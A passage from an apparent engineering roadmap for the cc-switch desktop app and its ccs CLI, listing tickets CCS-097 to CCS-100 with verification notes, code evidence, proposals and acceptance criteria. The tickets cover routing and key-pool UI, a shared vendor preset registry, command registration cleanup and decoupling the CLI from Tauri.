- [ ] Deleting a conflict at line N removes only line N; other assignments of the same variable remain
- [ ] A Unix process-env conflict can never produce a success toast

Sources: X4-05 (spot-checked:confirmed), X4-16 (finder-reported), X4-14 (finder-reported), X4-15 (finder-reported), B8-10 (verified:partially)

### CCS-097 — Ship routing and key-pool UI with per-key status; make rotation work for Grok Build

`improve` · **P3** · M3 · track D (Proxy correctness) · severity medium · effort L · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B28 (d2dc65bdc). P2-17 per-key cooldown UI and key attribution carried forward.

**Problem.** PRODUCT-13 is reported DONE, but users can't create a model rule or choose least-latency or cheapest. Users who set strategy, sticky sessions or weights with failover off see no effect and no explanation.

**Verification notes.** The backend has LeastLatency, Cheapest and model_rules (routing.rs:60-89,157-158@pr1; commit 8b051275e). But src/types/proxy.ts:141-154@pr1 declares only three strategies and no modelRules, and RoutingConfigPanel offers only priority, roundRobin and weighted (RoutingConfigPanel.tsx:75-94). Nothing in src/ references modelRules, leastLatency, cheapest or import_external_config (commands/external_import.rs:162-170 has no caller, not even in bindings.ts). STATUS.md:517 marks PRODUCT-13 DONE, although its acceptance (a rule routes to the cheapest provider and the log names the rule) cannot be reached by users. The trace does record routingRule (forwarder.rs:290-294). Correction on the gating part: ProxyTabContent's failoverDisabled (ProxyTabContent.tsx:209-210) means '!isRunning || !takeover', not the per-app auto-failover flag. With auto_failover_enabled off, strategy, sticky sessions and rules indeed do nothing (provider_router.rs:72-80,105-114; routing.rs:373-375). maxConcurrentPerProvider still applies (forwarder.rs:543-567), so only the strategy, sticky, weights and rules controls should be gated, and on auto_failover_enabled.

**Evidence**

- `src/components/proxy/RoutingConfigPanel.tsx:75` @pr1 — only priority, roundRobin, weighted
- `src/types/proxy.ts:142` @pr1 — RoutingStrategy has 3 values; RoutingConfig has no modelRules
- `src/components/settings/ProxyTabContent.tsx:238` @pr1 — panel rendered without any gating
- `src-tauri/src/proxy/provider_router.rs:72` @pr1 — with auto-failover off only the current provider is selected
- `src-tauri/src/provider/mod.rs:395` @pr1 — ApiKeyPoolEntry exists only in the backend
- `src/lib/bindings.ts:2101` @pr1 — only frontend reference
- `src-tauri/src/proxy/key_pool.rs:130` @pr1 — process-global cooldown state with no read command
- `docs/roadmap/STATUS.md:535` @pr1 — PRODUCT-32 marked DONE
- `src-tauri/src/proxy/key_pool.rs:103` @pr1 — with_key fallback writes nothing without an env object
- `src-tauri/src/proxy/key_pool.rs:28` @pr1 — KEY_FIELDS: no Grok TOML or Codex config slot

**Proposal.** 1) Types: add 'leastLatency' and 'cheapest' to RoutingStrategy; add a ModelRoutingRule type {name, pattern, providers, strategy?, exclusive} and modelRules to RoutingConfig, or derive both from the specta bindings. 2) RoutingConfigPanel: add the two strategies; for cheapest, list each queue provider's meta.costMultiplier. Add a rules editor: ordered list (first match wins), pattern input with a live match preview using the same '*'-only case-insensitive glob as routing.rs glob_match, provider multi-select from useFailoverQueue, optional strategy, exclusive switch, add/edit/delete/reorder. The panel already spreads the saved draft, so unknown fields survive saves. 3) Gating: read the app's auto_failover_enabled (useProxyConfigForApp) and disable strategy, sticky, weights and rules with a hint when it is off; keep maxConcurrentPerProvider enabled. 4) Show the routingRule trace entry in RecentRequestsPanel and the request log. 5) Either add UI for import_external_config (claude-code-router import) or remove the command. 6) Set PRODUCT-13 to PARTIAL in STATUS.md until this ships; zh/en/ja strings; component tests for rule CRUD, strategy persistence and the disabled state. Ship together with P2-10, P2-11 and P2-14.

**Also covers**

- P2-17: Ship key-pool UI with per-key status and key attribution in usage logs
- P2-16: Make key rotation work for Grok Build and pool-only providers; cool down by key

**Acceptance criteria**

- [ ] User can create, edit and delete a model rule and see it in the request trace
- [ ] leastLatency and cheapest are selectable and survive a save and reload
- [ ] Panel is disabled with explanatory text when failover is off
- [ ] zh/en/ja strings and component tests
- [ ] User can add, remove and reorder pool keys, and the changes persist
- [ ] Test: a Grok Build provider with a 2-key pool sends key2 after a 429 on key1

Sources: P2-12 (verified:partially), P2-17 (verified:confirmed), P2-16 (verified:confirmed) · previous roadmap: PRODUCT-13, PRODUCT-32, PROXY-19

### CCS-098 — Introduce a single vendor registry that generates per-app presets with stable ids

`refactor` · **P3** · M3 · track G (Frontend correctness, a11y and i18n) · severity high · effort XL · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004, CCS-087

Ticket status (2026-12-16): **partial**. First increment: vendor registry (src/config/vendors) for PackyCode, AIGoCode and Cubence with per-app snapshots (B28). Remaining: move the other shared vendors, per-vendor model lists and protocol facts, single-source model ids, vendor hosts out of src-tauri, promotion expiry dates.

**Problem.** Each vendor change costs up to 7 manual edits. Per-client URL and auth rules are rederived by hand every time, which is the root cause of most correctness findings in this area. Reviewers cannot see whether all apps were updated.

**Verification notes.** The cited comments exist: Desktop presets are 'translated from' the Claude presets (src/config/claudeDesktopProviderPresets.ts:9@main), Hermes has a block 'synced from Claude' with field-mapping rules (hermesProviderPresets.ts:595-597@main), and Kimi asks to stay consistent with codex/hermes/opencode (claudeProviderPresets.ts:490@main). The 7 per-app preset files hold about 10,746 lines. Drift is real: MiniMax-M3 appears only in codexProviderPresets.ts (8 hits) while the other apps still list MiniMax-M2.7. PR #1 moved only Gemini to JSON data (src/config/presets/gemini.json, FE-ARCH-34) and added a preset id registry (FE-PROV-19); there is no shared vendor registry. The exact vendor/commit statistics were not recounted.

**Evidence**

- `src/config/claudeDesktopProviderPresets.ts:9` @main — '翻译来源：src/config/claudeProviderPresets.ts' (translated from the Claude presets)
- `src/config/hermesProviderPresets.ts:595` @main — '以下为从 Claude 应用预设同步而来' (synced from Claude) plus the field-mapping rules
- `src/config/claudeProviderPresets.ts:490` @main — comment asks to stay consistent with codex/hermes/opencode by hand
- `src/config/codexProviderPresets.ts:56` @main — generateThirdPartyConfig, a partial per-app generator that already exists
- `src/components/providers/forms/ProviderForm.tsx:702` @main — id claude-${index} computed after .filter((p) => !p.hidden) at line 700
- `src/components/providers/AddProviderDialog.tsx:185` @main — presets[presetIndex] indexes the unfiltered providerPresets
- `src/config/claudeProviderPresets.ts:69` @main — hidden?: boolean is supported
- `src-tauri/src/codex_config.rs:49` @pr1 — CODEX_WEB_SEARCH_REJECT_HOSTS / _MODEL_PREFIXES
- `src-tauri/src/claude_desktop_config.rs:45` @pr1 — DEFAULT_PROXY_ROUTES
- `src-tauri/src/codex_config.rs:439` @upstream — CODEX_RESERVED_MODEL_PROVIDER_IDS (+amazon-bedrock-runtime, mirrored in TS)

**Proposal.** Treat this as an epic and do it after F5-20's invariant suite, which serves as the safety net. Start src/config/vendors/ with the vendors present in all 7 apps, keep the existing exported arrays as generated outputs, and pin their output with per-app snapshot tests.

**Also covers**

- F5-16: Replace index-based preset IDs with stable slugs; hidden filter misaligns lookups
- P5-16: Do CFG-19 after the upstream merge: single vendor/model capability table
- F5-18: Give partner promotions a lifecycle: expiry dates, one retirement point, live badge

**Acceptance criteria**

- [ ] For migrated vendors, the generated arrays deep-equal today's arrays except for intended fixes (snapshot test)
- [ ] Adding a new vendor to all apps touches one registry file plus locale keys
- [ ] Literal model ids such as 'MiniMax-M2.7' appear at most once in src/config (as constants)
- [ ] With a fixture preset marked hidden, ProviderForm and AddProviderDialog resolve the same preset object
- [ ] rg 'minimaxi.com|xiaomimimo' src-tauri/src only hits the resource loader and tests
- [ ] Unit test with a mocked date: an expired promotion does not render in ApiKeySection

Sources: F5-17 (spot-checked:confirmed), F5-16 (finder-reported), P5-16 (finder-reported), F5-18 (finder-reported)

### CCS-099 — Generate the invoke handler from tauri-specta and remove unused commands, wrappers and dead code

`refactor` · **P3** · M3 · track H (Platform, performance and developer experience) · severity medium · effort L · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **partial**. First increment: specta-typed commands with an allowlist ratchet for untyped ones (B25). Remaining: type the 182 allowlisted commands, replace generate_handler!, remove or wire 26 uncalled commands; maintainer dismisses two CodeQL false positives on the command lists.

**Problem.** Every new command must be added to two Rust lists and, if untyped, to a hand-written TS wrapper. Drift between the TS wrapper and the Rust signature is only caught at runtime. Porting upstream's ~20 new commands (Pi, xAI OAuth, models.dev, ...) will add more untyped commands unless the registry changes first.

**Verification notes.** bindings.rs builds a tauri-specta Builder with collect_commands! listing 172 commands (src-tauri/src/commands/bindings.rs:32-35@pr1). lib.rs keeps a separate tauri::generate_handler! with about 354 entries (lib.rs:839@pr1). The tree has 364 `#[tauri::command` attributes but only 174 `#[specta::specta]`. CodeQL flags both lists as 'Hard-coded cryptographic value' (bindings.rs:35 and lib.rs:839 in scratchpad i1_codeql.tsv / p1_codeql.txt).

**Evidence**

- `src-tauri/src/commands/bindings.rs:31` @pr1 — collect_commands! lists 172 typed commands
- `src-tauri/src/lib.rs:839` @pr1 — generate_handler! lists 360 commands by hand
- `src-tauri/src/commands/bindings.rs:35` @pr1 — CodeQL 'hard-coded cryptographic value' false positive on this list
- `src-tauri/src/commands/external_import.rs:71` @pr1 — scan_external_imports: no caller in src/
- `src-tauri/src/commands/external_import.rs:168` @pr1 — import_external_config: no caller
- `src-tauri/src/commands/instrument.rs:158` @pr1 — get_command_stats: no caller
- `src-tauri/src/lib.rs:905` @pr1 — claude plugin status/read/applied registered, unused
- `src-tauri/src/lib.rs:854` @pr1 — get_config_status / get_claude_config_status unused
- `src-tauri/src/lib.rs:1236` @pr1 — lightweight IPC wrappers unused
- `src-tauri/src/lib.rs:894` @pr1 — copilot optimizer get/set: backend only, no UI

**Proposal.** First add a test that every #[tauri::command] is either in the specta builder or on an explicit untyped allowlist. Migrate the commands per api/*.ts file, then switch to builder.invoke_handler() once the allowlist is empty. Dismiss the two CodeQL alerts as false positives with a reason.

**Also covers**

- P6-09: Wire or remove 13 registered commands with no frontend caller (incl. external import)
- B8-21: Unregister unused IPC commands and add a Copilot optimizer settings UI
- F2-20: Delete the remaining dead IPC wrappers (copilot.ts, legacy mcp.ts, settingsApi) and unregister the unused legacy copilot_* commands
- B9-15: Remove the 11 remaining unused legacy MCP/skill IPC commands (2 still write ~/.claude.json outside the DB)
- B2-22: Remove remaining dead proxy code: unconstructed error variants, unguarded permit API, blanket dead_code allows
- B3-22: Delete the unused proxy providers/models module and test-only dead_code wrappers
- B1-18: Remove dead legacy proxy control-plane code and write-only flags
- F4-20: Delete remaining dead components (ColorPicker, mode-toggle, TerminalIcons) and the unreachable MCP TOML branch

**Acceptance criteria**

- [ ] One registry: lib.rs has no generate_handler!
- [ ] Test fails when a #[tauri::command] is not registered/typed
- [ ] Typed coverage tracked and at 100% before the upstream command port is merged
- [ ] Zero registered commands without a caller or an allowlist entry
- [ ] The CI script runs and reports no unexplained unused commands
- [ ] copilot_get_token* no longer in invoke_handler
- [ ] rg finds no references to the removed command names in src/ or src-tauri/src

Sources: P6-08 (spot-checked:confirmed), P6-09 (finder-reported), B8-21 (verified:partially), F2-20 (verified:confirmed), B9-15 (verified:partially), B2-22 (verified:confirmed), B3-22 (verified:confirmed), B1-18 (verified:confirmed), F4-20 (verified:confirmed) · previous roadmap: CFG-31, CMD-02, CMD-20, CMD-47, DB-37, FE-ARCH-13, FE-UI-05, PRODUCT-60, PROV-22, PROXY-22, PROXY-28, SVC-32, SVC-51

### CCS-100 — Decouple the ccs CLI from Tauri/WebKit as the first step of the crate split

`improve` · **P3** · M3 · track H (Platform, performance and developer experience) · severity medium · effort XL · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004, CCS-099

Ticket status (2026-12-16): **partial**. Quick win and first decoupling step: ccs shipped and checked in release artifacts, CLI guarded against commands/tauri (B29, review fixes). Remaining: cc-switch-core crate without tauri, ccs writes delegated to the running app, ccs on PATH on macOS/Windows, full CLI tests against the release binary.

**Problem.** On a headless Linux server, a ccs built from this crate needs libwebkit2gtk-4.1, gtk3 and similar shared libraries just to print `ccs list`. Users of the desktop app get no ccs at all, so PRODUCT-10/11 reach almost no one. The binary is also another 100+ MB link of the full crate on every CI build.

**Verification notes.** `[[bin]] ccs` is part of the same crate (src-tauri/Cargo.toml:22-25@pr1), and ccs.rs just calls cc_switch_lib::cli::main() (src/bin/ccs.rs:3-5@pr1). The lib depends on tauri and about 10 tauri plugins (Cargo.toml:42-51, 118@pr1), so a Linux ccs links against WebKitGTK/GTK. docs/cli.md:22-23@pr1 states 'Installers do not ship ccs yet', and no workflow or script builds or packages ccs. One claim is overstated: PRODUCT-10's headless mode IS reachable by desktop users through `cc-switch --headless` in the shipped binary (main.rs:7-9@pr1). Only the ccs CLI (PRODUCT-11) is unshipped. The '100+ MB link' figure was not verified.

**Evidence**

- `src-tauri/Cargo.toml:23` @pr1 — [[bin]] ccs links the full cc_switch_lib (tauri, wry, webkit on Linux)
- `src-tauri/src/bin/ccs.rs:3` @pr1
- `docs/cli.md:22` @pr1 — 'Installers do not ship ccs yet'
- `src-tauri/src/cli/ops.rs:69` @pr1 — lock_hint: 'make the change in the desktop app ... or quit it'
- `src-tauri/src/cli/lock.rs:11` @pr1 — GUI holds the lock for its whole lifetime
- `src-tauri/src/cli/ops.rs:253` @pr1 — switch acquires LockOwner::Cli

**Proposal.** Quick win: package the existing ccs binary in release.yml next to cc-switch (deb/rpm /usr/bin, .app Contents/MacOS, NSIS bin dir). The core-crate split is a separate L/XL refactor for WebKit-free headless Linux.

**Also covers**

- P6-04: Let ccs write commands work while the GUI/headless proxy runs by delegating to the lock holder

**Acceptance criteria**

- [ ] `ldd target/release/ccs` shows no webkit/gtk libraries
- [ ] Release artifacts include a signed ccs for each platform
- [ ] ccs integration tests run in CI against the shipped binary
- [ ] `ccs switch claude X` succeeds while the GUI is running, and the GUI tray/UI reflect the change

Sources: P6-11 (spot-checked:partially), P6-04 (finder-reported)
